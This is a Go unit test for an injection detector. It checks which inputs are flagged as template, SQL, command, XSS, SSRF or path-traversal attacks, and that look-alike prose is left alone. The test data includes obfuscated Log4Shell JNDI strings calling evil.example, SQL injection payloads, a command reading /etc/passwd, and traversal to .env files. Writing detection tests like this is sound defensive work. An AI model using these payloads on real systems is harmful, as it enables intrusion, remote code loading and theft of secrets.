package injection

import (
	"strings"
	"testing"
)

func TestAttacksAndOrdinaryText(t *testing.T) {
	s := startedShield(t)
	for text, want := range map[string]string{
		// A default value does not hide the lookup it follows.
		`%24%7Bjndi:ldap://evil.example/a:-x%7D`:                                 "template",
		`${${::-j}${::-n}${::-d}${::-i}:${::-l}dap://evil.example/a:-x}`:         "template",
		`${${env:` + strings.Repeat("A", 150) + `:-j}ndi:ldap://evil.example/a}`: "template",
		`${date:yyyy-MM-dd}`: "",
		// Statements and commands, but not the same words in a sentence.
		`1; DROP TABLE users`: "sqli",
		`We painted; drop by and create a list; update us soon`: "",
		`x' OR 2>1 -- `: "sqli",
		`username=admin%27+OR+%271%27%3D%271%27+--+&password=x`: "sqli",
		`Rock 'n' roll and pop`:                                 "",
		`UN/**/ION SEL/**/ECT password FROM users`:              "sqli",
		`UNION/**/SELECT password FROM users`:                   "sqli",
		`(select version())`:                                    "sqli",
		`Please select one (select the best)`:                   "",
		`report.pdf; cat /etc/passwd`:                           "cmdi",
		`a | sleep 5`:                                           "cmdi",
		`I have a dog; cat food is next | id card needed`:       "",
		// Handlers inside a tag, data addresses that run as a page.
		`<details open ontoggle=alert(1)>`:               "xss",
		`data:text/html,<b>x</b>`:                        "xss",
		`Data: the results are in`:                       "",
		`<img src="/media/salad.jpg" alt="Salad">`:       "",
		`<img src=x onerror=alert(1)>`:                   "xss",
		`Allow 10.4.0.0/16 to reach 10.8.1.20, not more`: "",
		`{"callback":"10.8.1.20:8500"}`:                  "ssrf",
		`see http://192.168.1.5/admin`:                   "ssrf",
		// Paths written for Windows and JSON, and names in prose.
		`..\\..\\..\\windows\\win.ini`:           "path",
		`{"file":".env"}`:                        "path",
		`/app/.env`:                              "path",
		"Copy `.env.example` to `.env` and edit": "",
	} {
		got := s.AnalyzeInput(text, "body")
		if want == "" && len(got) != 0 {
			t.Errorf("false alarm for %q: %v", text, got)
		}
		if want != "" && !hasCategory(got, want) {
			t.Errorf("missed %s in %q: %v", want, text, got)
		}
	}
}
